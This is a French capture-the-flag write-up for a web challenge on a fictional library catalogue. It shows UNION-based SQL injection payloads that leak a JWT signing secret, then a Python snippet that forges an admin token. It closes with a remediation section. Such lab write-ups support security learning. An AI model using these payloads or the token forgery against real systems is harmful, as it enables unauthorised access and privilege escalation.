# Bibliothèque des Rives, writeup

**Catégorie :** Web
**Points :** 200
**Auteur :** Loufa

## Résumé

La recherche du catalogue est vulnérable à une injection SQL. Elle permet de lire la clé qui signe les jetons de session. Avec cette clé, on fabrique un jeton administrateur.

## Reconnaissance

La page "Mon espace" donne un accès de démonstration (`000123` / `bienvenue`). Après connexion, le cookie `lecteur_token` est un JWT :

```json
{"sub": "000123", "name": "Lecteur invité", "role": "lecteur", "exp": ...}
```

La page `/gestion` répond 403. Seul le rôle `admin` peut l'ouvrir.

## Exploitation

1. Injection SQL. Une apostrophe dans la recherche donne une erreur générique. La requête met la recherche entre parenthèses et sélectionne 8 colonnes. On liste les tables, puis on lit la table `config` :

```text
/catalogue?q=zzz') UNION SELECT 1,name,2,3,4,5,6,7 FROM sqlite_master WHERE type='table'--
/catalogue?q=zzz') UNION SELECT 1,cle,valeur,3,4,5,6,7 FROM config--
```

La ligne `jwt_secret` donne la clé HMAC.

2. Jeton forgé. On met `role` à `admin` et on signe en HS256 avec cette clé :

```python
import jwt, time
token = jwt.encode({"sub": "direction", "name": "Direction", "role": "admin",
                    "exp": int(time.time()) + 3600}, SECRET, algorithm="HS256")
```

On envoie ce jeton dans le cookie `lecteur_token` et on ouvre `/gestion`. Le drapeau y est affiché.

## Le correctif

Utiliser des requêtes paramétrées. Ne pas ranger la clé de signature dans la base du catalogue : la garder dans un gestionnaire de secrets et la changer après la fuite.

## Drapeau

`NDH{...}` (forme donnée à titre d'exemple seulement, jamais le vrai drapeau d'une instance)

## Outils utilisés

- Un navigateur et ses outils de développement
- jwt.io ou la bibliothèque PyJWT
